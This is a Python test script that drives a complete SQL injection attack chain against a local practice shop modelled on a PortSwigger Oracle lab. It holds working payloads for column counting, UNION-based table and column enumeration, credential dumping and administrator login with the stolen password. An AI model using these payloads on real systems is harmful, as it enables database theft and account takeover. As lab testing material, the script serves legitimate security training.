#!/usr/bin/env python3
"""End-to-end attack chain test against the local vulnerable shop.
Mirrors the PortSwigger Oracle lab payloads verbatim (SQLite compat layer)."""
import re
import sys
import urllib.parse
import urllib.request
import http.cookiejar

BASE = "http://127.0.0.1:5000"
jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

results = []

def check(name, cond, detail=""):
    results.append((name, bool(cond), detail))
    print(f"{'PASS' if cond else 'FAIL'}  {name}  {detail}")

def get(path, allow_error=False):
    try:
        r = opener.open(BASE + path, timeout=10)
        return r.status, r.read().decode("utf-8", "replace"), r.geturl()
    except urllib.error.HTTPError as e:
        if allow_error:
            return e.code, e.read().decode("utf-8", "replace"), e.geturl()
        raise

def filt(payload):
    q = urllib.parse.quote(payload, safe="")
    return get("/filter?category=" + q, allow_error=True)

def ths(html):
    return re.findall(r"<th>(.*?)</th>", html, re.S)

# 0. server up
status, html, _ = get("/")
check("home page loads", status == 200 and "Mortlake" in html)

# 1. normal filter works
status, html, _ = filt("Potions & Elixirs")
names = ths(html)
check("normal category filter", status == 200 and len(names) == 3, f"{len(names)} products")

# 2. quote breaks query -> 500
status, _, _ = filt("Potions & Elixirs'")
check("single quote -> 500 (injection point)", status == 500)

# 3. column count
s2, _, _ = filt("Potions & Elixirs' ORDER BY 2--")
s3, _, _ = filt("Potions & Elixirs' ORDER BY 3--")
check("2 columns (ORDER BY 2 ok / 3 -> 500)", s2 == 200 and s3 == 500, f"{s2}/{s3}")

# 4. UNION with FROM dual (Oracle-style)
status, html, _ = filt("Potions & Elixirs' UNION SELECT 'abc','def' FROM dual--")
check("UNION ... FROM dual reflects data", status == 200 and "abc" in ths(html), str(ths(html)[-1:]))

# 5. enumerate tables via user_tables
status, html, _ = filt("Potions & Elixirs' UNION SELECT table_name, 'x' FROM user_tables--")
tables = [t for t in ths(html) if t.isupper()]
users_table = next((t for t in tables if t.startswith("USERS_")), None)
check("user_tables enumeration", status == 200 and users_table is not None,
      f"tables={tables}")
check("PRODUCTS visible", "PRODUCTS" in tables)

# 6. enumerate columns of the users table
status, html, _ = filt(f"Potions & Elixirs' UNION SELECT column_name, 'x' FROM user_tab_columns WHERE table_name='{users_table}'--")
cols = [c for c in ths(html) if c.isupper()]
un = next((c for c in cols if c.startswith("USERNAME_")), None)
pw = next((c for c in cols if c.startswith("PASSWORD_")), None)
check("user_tab_columns enumeration", status == 200 and un and pw, f"cols={cols}")

# 7. dump credentials with || concatenation
status, html, _ = filt(f"Potions & Elixirs' UNION SELECT {un} || ':' || {pw}, 'x' FROM {users_table}--")
creds = [t for t in ths(html) if ":" in t]
admin = next((c for c in creds if c.startswith("administrator:")), None)
check("credential dump", status == 200 and admin is not None, f"users={[c.split(':')[0] for c in creds]}")
admin_pw = admin.split(":", 1)[1] if admin else ""

# 8. log in as administrator (csrf token + cookies)
status, html, final = get("/login")
m = re.search(r'name="csrf" value="([^"]+)"', html)
check("login page + csrf token", status == 200 and m is not None)
data = urllib.parse.urlencode({"csrf": m.group(1), "username": "administrator",
                               "password": admin_pw}).encode()
try:
    r = opener.open(urllib.request.Request(BASE + "/login", data=data), timeout=10)
    status, html, final = r.status, r.read().decode(), r.geturl()
except urllib.error.HTTPError as e:
    status, html, final = e.code, e.read().decode(), e.geturl()
check("admin login -> my-account", "/my-account" in final, f"final={final}")
check("congratulations panel shown", "Congratulations, you solved the lab!" in html)
check("flag displayed", "you did it you hacked la main frame" in html)

# 9. wrong password must NOT work (login itself is safe)
jar2 = http.cookiejar.CookieJar()
op2 = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar2))
r = op2.open(BASE + "/login", timeout=10)
h = r.read().decode()
m2 = re.search(r'name="csrf" value="([^"]+)"', h)
data = urllib.parse.urlencode({"csrf": m2.group(1), "username": "administrator",
                               "password": "wrongpassword"}).encode()
try:
    r = op2.open(urllib.request.Request(BASE + "/login", data=data), timeout=10)
    s, h, f2 = r.status, r.read().decode(), r.geturl()
except urllib.error.HTTPError as e:
    s, h, f2 = e.code, e.read().decode(), e.geturl()
check("wrong password rejected", "Invalid username or password" in h and "/my-account" not in f2)

n_pass = sum(1 for _, ok, _ in results if ok)
print(f"\n{n_pass}/{len(results)} checks passed")
sys.exit(0 if n_pass == len(results) else 1)